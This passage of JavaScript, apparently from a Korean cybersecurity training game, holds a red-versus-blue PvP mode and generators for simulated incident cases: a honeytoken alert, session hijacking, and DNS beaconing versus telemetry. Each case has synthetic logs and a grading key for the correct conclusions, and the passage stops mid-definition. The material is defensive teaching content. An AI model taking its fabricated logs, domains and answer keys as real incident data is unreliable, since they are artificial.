// 전략서의 명령 구문을 탭하면 터미널로 가져온다(틀만 — <대상>·파라미터는 직접 채움).
byId('guideBody').addEventListener('click', e => {
  const b = e.target.closest('.gk-ins'); if (!b) return;
  byId('guideModal').hidden = true; typeCmd(b.dataset.ins);
  toast('전략서에서 명령 틀을 가져왔어요 — <대상>·파라미터를 채워 실행하세요');
});
byId('guideBtn').addEventListener('click', () => {
  guideInsert = false;
  byId('guideModal').querySelectorAll('.gtab').forEach(t => t.classList.toggle('on', t.dataset.gt === 'ext'));
  renderGuide('ext'); byId('guideModal').hidden = false;
});
byId('guideModal').querySelectorAll('.gtab').forEach(t => t.addEventListener('click', () => {
  byId('guideModal').querySelectorAll('.gtab').forEach(b => b.classList.toggle('on', b === t));
  renderGuide(t.dataset.gt); SFX.blip();
}));
byId('guideX').addEventListener('click', () => { byId('guideModal').hidden = true; guideInsert = false; });
byId('teachGo').addEventListener('click', () => { byId('teachModal').hidden = true; focusTin(); SFX.blip(); });

/* ───────── 온라인 대전 (PvP) ───────── */
const PVP = { on: false, ws: null, role: null, side: null, code: null, peer: false, seed: null, opGoal: 0, opStage: 0 };
function pvpWsUrl() { const p = location.protocol === 'https:' ? 'wss:' : 'ws:'; return `${p}//${location.host}`; }
function pvpSend(obj) { if (PVP.ws && PVP.ws.readyState === 1) PVP.ws.send(JSON.stringify(obj)); }
function pvpConnect(cb) {
  if (PVP.ws) { try { PVP.ws.close(); } catch (e) {} }
  const ws = new WebSocket(pvpWsUrl()); PVP.ws = ws;
  ws.onopen = () => { if (cb) cb(); };
  ws.onmessage = e => { try { pvpRecv(JSON.parse(e.data)); } catch (err) {} };
  ws.onclose = () => { if (PVP.on && PVP.peer) { PVP.peer = false; toast('⚠️ 상대 연결이 끊겼어요', true); } };
  ws.onerror = () => toast('⚠️ 서버에 연결할 수 없어요', true);
}
function pvpCreate(side) { pvpConnect(() => pvpSend({ t: 'create', side })); }
function pvpJoin(code) { pvpConnect(() => pvpSend({ t: 'join', code: code.toUpperCase().trim() })); }
function pvpRecv(msg) {
  if (msg.t === 'room') {
    PVP.on = true; PVP.role = msg.role; PVP.side = msg.side; PVP.code = msg.code;
    byId('pvpBody').hidden = true; byId('pvpWait').hidden = false;
    byId('pvpMy').innerHTML = PVP.side === 'red' ? '🗡️ <b style="color:var(--red)">창</b>으로 참전' : '🛡️ <b style="color:var(--blue)">방패</b>로 참전';
    byId('pvpCodeDisp').textContent = PVP.code;
    byId('pvpStatus').textContent = '상대를 기다리는 중…'; byId('pvpStatus').className = 'pvp-status wait';
  } else if (msg.t === 'joinErr') {
    toast(msg.why === 'full' ? '방이 가득 찼어요' : '방을 찾을 수 없어요', true);
  } else if (msg.t === 'peer') {
    PVP.peer = msg.joined;
    if (msg.joined) {
      byId('pvpStatus').textContent = '상대 접속! 사건 생성 중…'; byId('pvpStatus').className = 'pvp-status go';
      if (PVP.role === 'host') {
        const seed = 'PVP' + Date.now().toString(36).toUpperCase();
        PVP.seed = seed; pvpSend({ t: 'start', seed, diff: G.diff });
        setTimeout(() => pvpStartGame(seed), 400);
      }
    } else if (PVP.on) {
      toast('⚠️ 상대가 나갔어요', true);
      if (M && !M.won && !M.lost) { M.won = true; stopTimer(); finishMission('🏆', '상대 이탈', '상대가 나가서 승리했어요!', [], null, false, ''); }
    }
  } else if (msg.t === 'start' && PVP.role === 'guest') {
    PVP.seed = msg.seed; if (msg.diff && DIFFS[msg.diff]) G.diff = msg.diff;
    setTimeout(() => pvpStartGame(msg.seed), 400);
  } else if (msg.t === 'pvp') { pvpEvent(msg); }
}
function pvpStartGame(seed) {
  PVP.opGoal = 0; PVP.opStage = 0;
  byId('pvpModal').hidden = true;
  if (PVP.side === 'red') { startRandom('new', seed); beginMission(); }
  else { startBlueRandom('new', seed); beginMission(); }
}
function pvpEvent(msg) {
  if (!M || !PVP.on) return;
  if (msg.k === 'goal' && PVP.side === 'blue') {
    PVP.opGoal = msg.g; pvpUpdateOpp();
    M.meter = Math.min(99, M.meter + 15); setMeter(M.meter);
    const names = ['정찰', '열거', '침투', '내부이동', '비번 탈취', '권한 상승', '목표 접근'];
    toast('⚔️ 창이 ' + (names[msg.g] || '진행') + '!', true); SFX.alarm();
  } else if (msg.k === 'defense' && PVP.side === 'red') {
    PVP.opStage = msg.s + 1; pvpUpdateOpp();
    M.trace = Math.min(99, M.trace + 25); setMeter(M.trace);
    toast('🛡️ 방패가 ' + (msg.s + 1) + '단계 방어 완료! 추적도 +25%', true); SFX.alarm(); shake = .6;
  } else if (msg.k === 'win') {
    if (M.won || M.lost) return;
    if (msg.w !== PVP.side) {
      M.lost = true; stopTimer(); setDanger(false);
      if (PVP.side === 'red') finishMission('🛡️', '차단당했어요!', '상대 방패가 모든 단계를 방어했어요.', [], null, true, redStats());
      else finishMission('🏴', '침투당했어요!', '상대 창이 보석을 열었어요.', [], null, true, blueStats());
    }
  }
}
function pvpUpdateOpp() {
  const el = byId('pvpOpp'); if (!PVP.on || !M) { el.hidden = true; return; }
  el.hidden = false;
  if (PVP.side === 'red') {
    const n = M.def.stages ? M.def.stages.length : 3;
    el.innerHTML = `<span class="pvp-ic">🛡️</span> 방패 방어 <span class="pvp-prog">${PVP.opStage}/${n}</span>`;
  } else {
    const n = redGoalsExt ? redGoalsExt().length : 6;
    el.innerHTML = `<span class="pvp-ic">⚔️</span> 창 진행 <span class="pvp-prog">${PVP.opGoal}/${n}</span>`;
  }
}
function pvpEnd() { PVP.on = false; PVP.peer = false; PVP.seed = null; if (PVP.ws) { try { PVP.ws.close(); } catch (e) {} PVP.ws = null; } byId('pvpOpp').hidden = true; }
function pvpResetModal() {
  byId('pvpBody').hidden = false; byId('pvpWait').hidden = true;
  byId('pvpIn').value = ''; byId('pvpModal').querySelectorAll('.pvp-side').forEach(b => b.classList.remove('on'));
}
byId('pvpBtn').addEventListener('click', () => { pvpResetModal(); byId('lobby').hidden = true; byId('pvpModal').hidden = false; });
byId('pvpClose').addEventListener('click', () => { if (PVP.ws) { try { PVP.ws.close(); } catch (e) {} PVP.ws = null; } PVP.on = false; byId('pvpModal').hidden = true; openLobby(); });
byId('pvpModal').querySelectorAll('.pvp-side').forEach(b => b.addEventListener('click', () => {
  byId('pvpModal').querySelectorAll('.pvp-side').forEach(x => x.classList.remove('on')); b.classList.add('on');
  pvpCreate(b.dataset.s);
}));
byId('pvpJoinForm').addEventListener('submit', e => { e.preventDefault(); const c = byId('pvpIn').value.trim(); if (c.length < 4) { toast('4자리 코드를 입력하세요', true); return; } pvpJoin(c); });

/* ───────── 시작 ───────── */
byId('back').addEventListener('click', () => { location.href = '/'; });
byId('sound').addEventListener('click', toggleSound);
byId('fs').addEventListener('click', toggleFS);
let gestureDone = false;
function firstGesture() { if (gestureDone) return; gestureDone = true; audioInit(); if (AU.ctx && AU.ctx.state === 'suspended') AU.ctx.resume(); startBGM(); wantFS(); }
addEventListener('pointerdown', firstGesture); addEventListener('keydown', firstGesture);
/* ───────── 시즌2 — 증거 기반 추론 사건 (사건 타입 레지스트리) ───────── */
// 각 사건 타입이 world/key/증거파일/질의DB/UI 라벨을 제공. 시즌1 미션 프레임과 격리(M.s2). 로컬 전용·시뮬레이션.
// 설계: docs/season2-slice.md
const S2_DOC = '/deploy/approved_vendors.docx';
const S2_WHO = ['human', 'scanner', 'ambiguous'], S2_MISS = ['none', 'session_src_ip', 'egress'];
function s2World(seed) {
  const r = seedRng('s2world:' + seed), pick = a => a[Math.floor(r() * a.length)];
  const whoOpened = pick(S2_WHO);
  const scannerTouchesDecoy = whoOpened === 'ambiguous' ? true : whoOpened === 'scanner' ? true : r() < 0.5;
  const missingLog = pick(S2_MISS);
  const humanUser = pick(['deploy', 'jiwoo', 'minho', 'sora', 'hyun']);
  const humanIp = '10.42.' + (1 + Math.floor(r() * 40)) + '.' + (10 + Math.floor(r() * 200));
  return { seed, whoOpened, scannerTouchesDecoy, missingLog, humanUser, humanIp, botIp: '10.42.0.9' };
}
function s2Key(w) {
  const attr = w.whoOpened === 'human' ? 'attr_human' : w.whoOpened === 'scanner' ? 'attr_scanner' : 'attr_unprovable';
  const altAttr = (w.whoOpened === 'human' && w.missingLog === 'session_src_ip') ? ['attr_unprovable'] : [];
  const reqEvidence = ['E1', 'E3'].concat(attr === 'attr_scanner' ? ['E2'] : []);
  const reval = []; if (w.missingLog === 'egress') reval.push('rv_egress'); if (w.missingLog === 'session_src_ip') reval.push('rv_srcip');
  const containment = (w.whoOpened === 'scanner' && w.scannerTouchesDecoy) ? 'ct_watch' : 'ct_isolate';
  return { attr, altAttr, reqEvidence, reval, containment, scopeCorrect: ['sc_read', 'sc_exfil_unconfirmed'], scopeOverclaim: 'sc_exfil_proven' };
}
// ── 허니토큰 '미끼 문서 경보' 사건 ──
function genHoneytokenCase(seed, role, diffKey) {
  const w = s2World(seed), key = s2Key(w);
  const humanOpens = w.whoOpened === 'human' || w.whoOpened === 'ambiguous', scannerOpens = w.scannerTouchesDecoy;
  const access = [];
  if (scannerOpens) access.push({ ts: '09:41:02', ip: w.botIp, session: 'sess-bot', method: 'GET', path: S2_DOC, status: 200, ua: 'deploy-checker/2.1' });
  if (humanOpens) access.push({ ts: '09:41:03', ip: w.missingLog === 'session_src_ip' ? '-' : w.humanIp, session: 'sess-h7', method: 'GET', path: S2_DOC, status: 200, ua: 'Mozilla/5.0' });
  access.push({ ts: '09:38:55', ip: w.humanIp, session: 'sess-h7', method: 'GET', path: '/deploy/readme.md', status: 200, ua: 'Mozilla/5.0' });
  access.push({ ts: '09:41:40', ip: '10.42.0.5', session: 'sess-ops', method: 'GET', path: '/metrics', status: 200, ua: 'Prometheus' });
  const audit = [];
  if (scannerOpens) audit.push({ ts: '09:41:02', session: 'sess-bot', usr: 'svc_scan', src_ip: w.botIp, action: 'file.read ' + S2_DOC });
  if (humanOpens) audit.push({ ts: '09:41:03', session: 'sess-h7', usr: w.humanUser, src_ip: w.missingLog === 'session_src_ip' ? '(missing)' : w.humanIp, action: 'file.read ' + S2_DOC });
  audit.push({ ts: '09:40:10', session: 'sess-bot', usr: 'svc_scan', src_ip: w.botIp, action: 'scan.start deploy_checklist' });
  const checklist = { window: '09:40-09:45', tool: 'deploy-checker/2.1', scope: ['/deploy/readme.md', '/deploy/manifest.json'].concat(w.scannerTouchesDecoy ? [S2_DOC] : []) };
  const egressNote = w.missingLog === 'egress'
    ? 'egress/DLP 로그: 09:30~10:00 구간 수집 누락 — 외부 전송 여부 확인 불가'
    : 'egress/DLP 로그: 해당 문서의 외부 전송 기록 없음(내부 열람만 관측)';
  const files = [
    { id: 'E1', file: 'access.log', alias: ['access', 'e1'], chip: 'E1 access.log', header: '# access.log — 문서 열람 기록',
      rows: access.map(r => `${r.ts}  ${r.ip.padEnd(15)} ${r.session.padEnd(8)} ${r.method} ${r.path} ${r.status} "${r.ua}"`) },
    { id: 'E3', file: 'audit.log', alias: ['audit', 'e3'], chip: 'E3 audit.log', header: '# audit.log — 세션 감사 기록',
      rows: audit.map(r => `${r.ts}  ${r.session.padEnd(8)} usr=${String(r.usr).padEnd(9)} src=${String(r.src_ip).padEnd(13)} ${r.action}`) },
    { id: 'E2', file: 'deploy_checklist.yaml', alias: ['checklist', 'deploy_check', 'e2', 'yaml'], chip: 'E2 deploy_checklist', header: '# deploy_checklist.yaml — 예약 점검 범위',
      rows: [`window: ${checklist.window}`, `tool: ${checklist.tool}`, 'scope:'].concat(checklist.scope.map(p => '  - ' + p + (p === S2_DOC ? '   # 허니토큰도 점검 범위에 포함' : ''))) },
    { id: 'EG', file: 'egress', alias: ['egress', 'dlp'], chip: 'DLP egress', header: '# egress / DLP', rows: [egressNote] },
  ];
  const db = { name: 'soc', version: 'logdb', host: 'siem', tables: {
    access_log: access.map(r => ({ ts: r.ts, ip: r.ip, session: r.session, path: r.path, status: r.status })),
    audit_log: audit.map(r => ({ ts: r.ts, session: r.session, usr: r.usr, src_ip: r.src_ip, action: r.action })),
  } };
  return { type: 'honeytoken', id: 's2_honeytoken_' + seed, seed, role, diff: diffKey, w, key, files, db,
    sqlReveal: { audit_log: 'E3', access_log: 'E1' }, cfg: S2_CFG.honeytoken };
}
// ── 동시 세션 하이재킹 사건 ──
const S2_ADMIN = 'sess-adm';
function s2SessWorld(seed) {
  const r = seedRng('s2sess:' + seed), pick = a => a[Math.floor(r() * a.length)];
  const truth = pick(['hijack', 'benign', 'ambiguous']);
  const missingLog = pick(['none', 'device_fp', 'mfa']);
  const impossibleTravel = truth === 'hijack' ? true : truth === 'benign' ? false : r() < 0.5;
  const user = pick(['admin', 'jiwoo', 'minho', 'sora', 'hyun']);
  const homeIp = '10.42.' + (1 + Math.floor(r() * 40)) + '.' + (10 + Math.floor(r() * 200));
  const geo2 = truth === 'hijack' ? '암스테르담(NL)' : pick(['암스테르담(NL)', '프랑크푸르트(DE)', '싱가포르(SG)']);
  // benign = 승인 VPN 출구/통신사 NAT 대역 · hijack = 미승인 ASN · ambiguous = 외부지만 VPN일 수도
  const vpnIp = '203.0.113.' + (10 + Math.floor(r() * 80));         // 사내 승인 VPN 출구 대역
  const badIp = '185.' + (20 + Math.floor(r() * 80)) + '.' + (1 + Math.floor(r() * 200)) + '.' + (1 + Math.floor(r() * 200));
  const secondIp = truth === 'benign' ? vpnIp : truth === 'hijack' ? badIp : (r() < 0.5 ? vpnIp : badIp);
  const secondAsn = (secondIp === vpnIp) ? 'AS64500 CORP-VPN(승인 목록)' : 'AS20473 CHOOPA(미승인)';
  const homeDev = 'dev-adm-01', secondDev = truth === 'benign' ? 'dev-adm-01' : 'dev-X9f2(신규)';
  return { seed, truth, missingLog, impossibleTravel, user, homeIp, secondIp, secondAsn, geo2, vpnIp, homeDev, secondDev };
}
function s2SessKey(w) {
  const attr = w.truth === 'hijack' ? 'attr_hijack' : w.truth === 'benign' ? 'attr_benign' : 'attr_unprovable';
  const altAttr = (w.truth === 'benign' && w.missingLog === 'device_fp') ? ['attr_unprovable'] : [];
  const reqEvidence = ['E1', 'E3'].concat(attr === 'attr_benign' ? ['E2'] : []);  // benign은 승인 VPN(E2) 입증 필요
  const reval = []; if (w.missingLog === 'device_fp') reval.push('rv_devicefp'); if (w.missingLog === 'mfa') reval.push('rv_mfa');
  const containment = w.truth === 'hijack' ? 'ct_isolate' : 'ct_watch';
  return { attr, altAttr, reqEvidence, reval, containment, scopeCorrect: ['sc_concurrent_observed', 'sc_takeover_unconfirmed'], scopeOverclaim: 'sc_takeover_proven' };
}
function genSessionCase(seed, role, diffKey) {
  const w = s2SessWorld(seed), key = s2SessKey(w);
  const devShown = w.missingLog === 'device_fp' ? '(missing)' : w.secondDev;
  const mfaRows = w.missingLog === 'mfa'
    ? ['# mfa.log — 재인증 로그', 'mfa.log: 09:30~10:00 구간 수집 누락 — 2번째 세션 재인증 여부 확인 불가']
    : ['# mfa.log — 재인증 로그',
       `09:12:33  ${w.user}  mfa=TOTP ok  ip=${w.homeIp}  (최초 로그인)`,
       (w.truth === 'benign'
         ? `09:40:58  ${w.user}  mfa=TOTP ok  ip=${w.secondIp}  (2번째 세션 — 재인증 성공)`
         : `09:41:01  ${w.user}  mfa=없음(재인증 기록 없이 기존 쿠키 재사용)  ip=${w.secondIp}`)];
  const session = [
    { ts: '09:12:30', ip: w.homeIp, session: S2_ADMIN, geo: '서울(KR)', dev: w.homeDev, ua: 'Chrome/122 macOS' },
    { ts: '09:41:00', ip: w.secondIp, session: S2_ADMIN, geo: w.geo2, dev: devShown, ua: 'Chrome/122 Windows' },
    { ts: '09:41:20', ip: w.homeIp, session: S2_ADMIN, geo: '서울(KR)', dev: w.homeDev, ua: 'Chrome/122 macOS' },
  ];
  const geoRows = ['# geoint — IP 지오·ASN·디바이스·이동가능성',
    `${w.homeIp.padEnd(15)} 서울(KR)  AS4766 홈/사내  dev=${w.homeDev}`,
    `${String(w.secondIp).padEnd(15)} ${w.geo2}  ${w.secondAsn}  dev=${devShown}`,
    `이동 분석: 서울→${w.geo2} 간격 ~1분 — ${w.impossibleTravel ? '물리적 이동 불가능(impossible travel)' : 'VPN/모바일 경유면 설명 가능'}`];
  const vpnRows = ['# vpn_registry.yaml — 승인 원격접속 출구',
    'approved_vpn_exits:', `  - ${w.vpnIp}        # CORP-VPN (AS64500)`, '  - 203.0.113.0/24   # CORP-VPN 대역',
    'carrier_nat_ranges:', '  - 100.64.0.0/10    # 통신사 CGNAT',
    (w.secondIp === w.vpnIp ? `# 참고: 2번째 세션 IP ${w.secondIp} 는 이 승인 목록에 포함됨` : `# 참고: 2번째 세션 IP ${w.secondIp} 는 승인 목록에 없음`)];
  const files = [
    { id: 'E1', file: 'session.log', alias: ['session', 'e1', 'auth'], chip: 'E1 session.log', header: '# session.log — 세션 활동(동일 쿠키)',
      rows: session.map(r => `${r.ts}  ${String(r.ip).padEnd(15)} ${r.session}  ${String(r.geo).padEnd(12)} dev=${String(r.dev).padEnd(12)} "${r.ua}"`) },
    { id: 'E3', file: 'geoint.log', alias: ['geo', 'geoint', 'e3', 'intel'], chip: 'E3 geoint', header: geoRows[0], rows: geoRows.slice(1) },
    { id: 'E2', file: 'vpn_registry.yaml', alias: ['vpn', 'registry', 'e2', 'yaml'], chip: 'E2 vpn_registry', header: vpnRows[0], rows: vpnRows.slice(1) },
    { id: 'EG', file: 'mfa.log', alias: ['mfa', 'reauth', 'eg'], chip: 'EG mfa.log', header: mfaRows[0], rows: mfaRows.slice(1) },
  ];
  const db = { name: 'soc', version: 'logdb', host: 'siem', tables: {
    session_log: session.map(r => ({ ts: r.ts, ip: r.ip, session: r.session, geo: r.geo, dev: r.dev })),
    geo_log: session.map(r => ({ ip: r.ip, geo: r.geo, dev: r.dev })),
  } };
  return { type: 'session', id: 's2_session_' + seed, seed, role, diff: diffKey, w, key, files, db,
    sqlReveal: { session_log: 'E1', geo_log: 'E3' }, cfg: S2_CFG.session };
}
// ── 비정상 DNS 질의 '정상 텔레메트리 vs C2 비컨' 사건 ──
const S2_DNS_HOST = 'ws-fin-07';
function s2DnsWorld(seed) {
  const r = seedRng('s2dns:' + seed), pick = a => a[Math.floor(r() * a.length)];
  const truth = pick(['c2', 'benign', 'ambiguous']);
  const missingLog = pick(['none', 'pcap', 'resolver']);
  const host = pick(['ws-fin-07', 'ws-hr-03', 'ws-dev-11', 'laptop-sora', 'laptop-minho']);
  const hostIp = '10.42.' + (1 + Math.floor(r() * 40)) + '.' + (10 + Math.floor(r() * 200));
  const vendorDom = pick(['events.sentinel-edr.io', 'telemetry.corp-av.net', 'rt.updates-vendor.com']);
  const badBase = pick(['sync-cdn-metrics.net', 'a1-telemetry-node.org', 'edge-dns-pool.cc']);
  // benign=승인 벤더 텔레메트리 · c2=신규등록 미상 도메인 · ambiguous=외부지만 둘 중 하나로 단정 불가
  const domain = truth === 'benign' ? vendorDom : truth === 'c2' ? badBase : pick([vendorDom, badBase]);
  const onAllowlist = truth === 'benign';
  const reputation = truth === 'benign' ? '알려진 벤더(검증됨)' : truth === 'c2' ? '신규 등록(<30일)·평판 없음' : '미상(평판 정보 없음)';
  const qType = truth === 'benign' ? 'HTTPS' : 'TXT';
  const highEntropy = truth === 'c2' || (truth === 'ambiguous' && r() < 0.5);
  const beaconSec = 60;                       // 세 경우 모두 규칙적 비컨 — 주기성만으론 구분 불가(핵심 함정)
  const bytesOut = truth === 'c2' ? (180 + Math.floor(r() * 120)) : truth === 'benign' ? (4 + Math.floor(r() * 6)) : (12 + Math.floor(r() * 24));
  const hx = () => { let s = ''; for (let i = 0; i < 16; i++) s += '0123456789abcdef'[Math.floor(r() * 16)]; return s; };
  return { seed, truth, missingLog, host, hostIp, domain, vendorDom, badBase, onAllowlist, reputation, qType, highEntropy, beaconSec, bytesOut, sub1: hx(), sub2: hx(), sub3: hx() };
}
function s2DnsKey(w) {
  const attr = w.truth === 'c2' ? 'attr_c2' : w.truth === 'benign' ? 'attr_benign' : 'attr_unprovable';
  const altAttr = (w.truth === 'benign' && w.missingLog === 'resolver') ? ['attr_unprovable'] : [];
  const reqEvidence = ['E1', 'E3'].concat(attr === 'attr_benign' ? ['E2'] : []);  // 정상 결론은 허용목록(E2) 입증 필요
  const reval = []; if (w.missingLog === 'pcap') reval.push('rv_pcap'); if (w.missingLog === 'resolver') reval.push('rv_resolver');
  const containment = w.truth === 'c2' ? 'ct_isolate' : 'ct_watch';
  return { attr, altAttr, reqEvidence, reval, containment, scopeCorrect: ['sc_beacon_observed', 'sc_exfil_unconfirmed'], scopeOverclaim: 'sc_exfil_proven' };
}
function genDnsCase(seed, role, diffKey) {
  const w = s2DnsWorld(seed), key = s2DnsKey(w);
  const qn = sub => w.highEntropy ? (sub + '.' + w.domain) : ('v2-' + sub.slice(0, 6) + '.' + w.domain);
  const dns = [
    { ts: '09:40:02', host: w.host, qname: qn(w.sub1), qtype: w.qType, size: w.qType === 'TXT' ? 198 : 42 },
    { ts: '09:41:02', host: w.host, qname: qn(w.sub2), qtype: w.qType, size: w.qType === 'TXT' ? 211 : 44 },
    { ts: '09:42:02', host: w.host, qname: qn(w.sub3), qtype: w.qType, size: w.qType === 'TXT' ? 205 : 43 },
    { ts: '09:39:40', host: w.host, qname: 'pool.ntp.org', qtype: 'A', size: 28 },
  ];
  const flow = [{ win: '09:40-09:43', host: w.host, dom: w.domain, period: '규칙적(약 ' + w.beaconSec + '초 간격)', entropy: w.highEntropy ? '높음(난수형 서브도메인)' : '낮음(구조적)', kb: w.bytesOut }];
  const allow = ['# telemetry_allowlist.yaml — 승인된 텔레메트리/업데이트 도메인', 'approved_telemetry:',
    `  - ${w.vendorDom}      # 보안 에이전트 텔레메트리(승인)`, '  - rt.updates-vendor.com   # 업데이트 채널(승인)',
    (w.onAllowlist ? `# 참고: 질의 도메인 ${w.domain} 는 이 허용목록에 포함됨` : `# 참고: 질의 도메인 ${w.domain} 는 승인 목록에 없음 · 평판: ${w.reputation}`)];
  const pcapRow = w.missingLog === 'pcap'
    ? 'pcap: 해당 구간 payload 캡처 없음 — 서브도메인/TXT 응답에 반출 데이터가 실렸는지 확인 불가'
    : (w.truth === 'c2' ? 'pcap: 서브도메인에 base32 유사 인코딩 관측 — 터널링 "의심"(복호·반출 내용은 미복원)' : 'pcap: 서브도메인은 벤더 세션ID 형식 — 반출 데이터 아님');
  const resolverRow = w.missingLog === 'resolver'
    ? 'resolver: 09:30~10:00 목적지 로그 수집 누락 — 질의 목적지 IP/ASN 확인 불가'
    : `resolver: ${w.domain} → ${w.truth === 'benign' ? '벤더 Anycast(검증 CDN)' : w.truth === 'c2' ? '신규 등록 네임서버(평판 없음)' : '미상 네임서버'} · 평판 ${w.reputation}`;
  const files = [
    { id: 'E1', file: 'dns.log', alias: ['dns', 'e1', 'query'], chip: 'E1 dns.log', header: '# dns.log — 외부 DNS 질의',
      rows: dns.map(r => `${r.ts}  ${r.host.padEnd(11)} ${String(r.qtype).padEnd(5)} ${r.qname}  (${r.size}B)`) },
    { id: 'E3', file: 'netflow.log', alias: ['netflow', 'flow', 'e3'], chip: 'E3 netflow', header: '# netflow — 질의 주기·엔트로피·바이트',
      rows: flow.map(r => `win=${r.win} host=${r.host} dom=${r.dom}  주기:${r.period}  엔트로피:${r.entropy}  누적:${r.kb}KB`) },
    { id: 'E2', file: 'telemetry_allowlist.yaml', alias: ['allowlist', 'telemetry', 'e2', 'yaml'], chip: 'E2 allowlist', header: allow[0], rows: allow.slice(1) },
    { id: 'EG', file: 'pcap.log', alias: ['pcap', 'payload', 'resolver', 'eg'], chip: 'EG pcap/resolver', header: '# pcap/resolver — payload·목적지 재검증', rows: [pcapRow, resolverRow] },
  ];
  const db = { name: 'soc', version: 'logdb', host: 'siem', tables: {
    dns_log: dns.map(r => ({ ts: r.ts, host: r.host, qtype: r.qtype, qname: r.qname, size: r.size })),
    flow_log: flow.map(r => ({ win: r.win, host: r.host, dom: r.dom, entropy: r.entropy, kb: r.kb })),
  } };
  return { type: 'dns', id: 's2_dns_' + seed, seed, role, diff: diffKey, w, key, files, db,
    sqlReveal: { dns_log: 'E1', flow_log: 'E3' }, cfg: S2_CFG.dns };
}
// ── 사건 레지스트리 ──
const S2_CASES = {
  honeytoken: { id: 'honeytoken', name: '미끼 문서 경보', ic: '🧪', build: genHoneytokenCase, worldFn: s2World },
  session: { id: 'session', name: '동시 세션 하이재킹', ic: '🔑', build: genSessionCase, worldFn: s2SessWorld },
  dns: { id: 'dns', name: '비정상 DNS 질의', ic: '📡', build: genDnsCase, worldFn: s2DnsWorld },
};
function genS2Case(seed, role, diffKey, type) { const t = S2_CASES[type] ? type : 'honeytoken'; return S2_CASES[t].build(seed, role, diffKey); }
// ── 사건별 UI/채점 라벨 설정 ──
const S2_CFG = {
  honeytoken: {
    title: '미끼 문서 경보', emoji: '🧪',
    brief: isRed => `09:41, 배포 점검 중 허니토큰 <code>${esc(S2_DOC)}</code> 열람 경보. ${isRed ? '승인된 평가자로서 <b>입증 가능한 최대 영향과 한계</b>를 발견 보고서로 남기세요.' : '관제로서 <b>업무 영향·오탐</b>을 고려해 대응하세요.'} 시간 일치만으론 결론이 안 나요 — 증거를 교차검증하세요.`,
    outHint: `증거 조회 터미널 — <b>help</b>, <code>grep '09:41' audit.log</code>, 또는 위 증거 버튼을 눌러 보세요.`,
    placeholder: "soc$ grep '09:41' audit.log",
    questions: [{ id: 'q_who', t: '누가 미끼 문서를 열었나?' }, { id: 'q_exfil', t: '고객/민감 문서가 외부로 반출됐나?' }, { id: 'q_benign', t: '정상 점검(오탐)일 가능성은?' }],
    concs: [{ id: 'attr_human', t: '사람 세션(sess-h7)이 문서를 열었다' }, { id: 'attr_scanner', t: '예약 점검 도구의 정상 동작(오탐)이다' }, { id: 'attr_unprovable', t: '기록만으로는 누가 열었는지 귀속 불가' }],
    scope: [{ id: 'sc_read', t: '문서 "열람"은 기록으로 관측됨(E1/E3)' }, { id: 'sc_exfil_unconfirmed', t: '외부 "반출"은 미확인(입증 안 됨)' }, { id: 'sc_exfil_proven', t: '외부 "반출"이 입증됨', danger: true }],
    reval: [{ id: 'rv_egress', t: 'egress/DLP 로그 재검증 필요' }, { id: 'rv_srcip', t: '세션 출발지 IP 재검증 필요' }],
    counterRed: '시간 일치만으로 단정하지 말 것 — 점검 도구(E2)도 같은 시각 같은 문서를 긁었을 수 있다',
    counterBlue: '경보=침해가 아닐 수 있다 — 정상 점검 범위(E2)를 먼저 배제하라',
    overclaimMsg: '⚠️ 과잉단정: "외부 반출 입증됨"은 반출 증거가 없어 과한 결론이에요. 입증 가능한 최대치는 "열람"입니다.',
    truth: w => (w.whoOpened === 'human' ? '사람 세션의 열람' : w.whoOpened === 'scanner' ? '예약 점검 도구의 정상 동작(오탐)' : '귀속 불가(두 세션 공존·기록 부족)'),
    truthExtra: w => `외부 반출 ${w.missingLog === 'egress' ? '입증 불가(egress 로그 누락)' : '미입증(열람만 관측)'}`,
    lesson: '관측된 사실과 추정을 구분하고, 입증 가능한 최대 영향과 미확인 범위를 함께 제시하는 것이 핵심이에요. "경보=침해"로 단정하지 마세요.',
  },
  session: {
    title: '동시 세션 하이재킹', emoji: '🔑',
    brief: isRed => `09:41, 관리자 세션 <code>${S2_ADMIN}</code>(동일 쿠키)이 <b>서울</b>과 <b>해외</b>에서 동시 활성 경보. ${isRed ? '승인된 평가자로서 <b>입증 가능한 것과 모르는 것</b>을 발견 보고서로 남기세요.' : '관제로서 <b>정상 세션을 끊는 비용(가용성)</b>을 고려해 대응하세요.'} 동시 접속만으론 결론이 안 나요 — VPN/디바이스/재인증을 교차검증하세요.`,
    outHint: `증거 조회 터미널 — <b>help</b>, <code>grep '09:41' session.log</code>, 또는 위 증거 버튼을 눌러 보세요.`,
    placeholder: "soc$ grep '09:41' session.log",
    questions: [{ id: 'q_who', t: '두 번째 위치의 세션은 공격자인가, 본인인가?' }, { id: 'q_takeover', t: '계정이 완전히 장악됐나?' }, { id: 'q_benign', t: '정상(VPN/모바일/출장) 가능성은?' }],
    concs: [{ id: 'attr_hijack', t: '두 번째 세션은 공격자의 세션 하이재킹이다' }, { id: 'attr_benign', t: '같은 사용자(승인 VPN/모바일)의 정상 접속이다' }, { id: 'attr_unprovable', t: '기록만으로는 공격자/본인 귀속 불가' }],
    scope: [{ id: 'sc_concurrent_observed', t: '두 위치 동시 세션 사용은 관측됨(E1/E3)' }, { id: 'sc_takeover_unconfirmed', t: '계정 완전 장악(비번 변경 등)은 미확인' }, { id: 'sc_takeover_proven', t: '계정 완전 장악이 입증됨', danger: true }],
    reval: [{ id: 'rv_devicefp', t: '디바이스 지문 재검증 필요' }, { id: 'rv_mfa', t: 'MFA/재인증 로그 재검증 필요' }],
    counterRed: '동시 접속=하이재킹으로 단정하지 말 것 — 승인 VPN/모바일 전환(E2·E3)이면 본인일 수 있다',
    counterBlue: '경보=침해가 아닐 수 있다 — 세션을 강제 만료하면 정상 관리자 업무가 끊긴다(가용성). 승인 VPN(E2)을 먼저 배제하라',
    overclaimMsg: '⚠️ 과잉단정: "계정 완전 장악 입증됨"은 증거가 없어 과한 결론이에요. 입증 가능한 최대치는 "동시 세션 사용 관측"입니다.',
    truth: w => (w.truth === 'hijack' ? '세션 하이재킹(공격자의 2번째 세션)' : w.truth === 'benign' ? '같은 사용자의 정상 접속(승인 VPN/모바일)' : '귀속 불가(두 세션 공존·핵심 기록 부족)'),
    truthExtra: w => `완전 장악 ${w.missingLog === 'mfa' ? '확인 불가(재인증 로그 누락)' : '미입증(세션 재사용만 관측)'}`,
    lesson: '동시 세션 경보는 하이재킹일 수도, VPN/모바일 전환일 수도 있어요. 디바이스·재인증·승인 출구를 교차검증해 "입증 가능한 것"과 "모르는 것"을 나누고, 정상 세션을 끊는 가용성 비용을 저울질하세요.',
  },
  dns: {
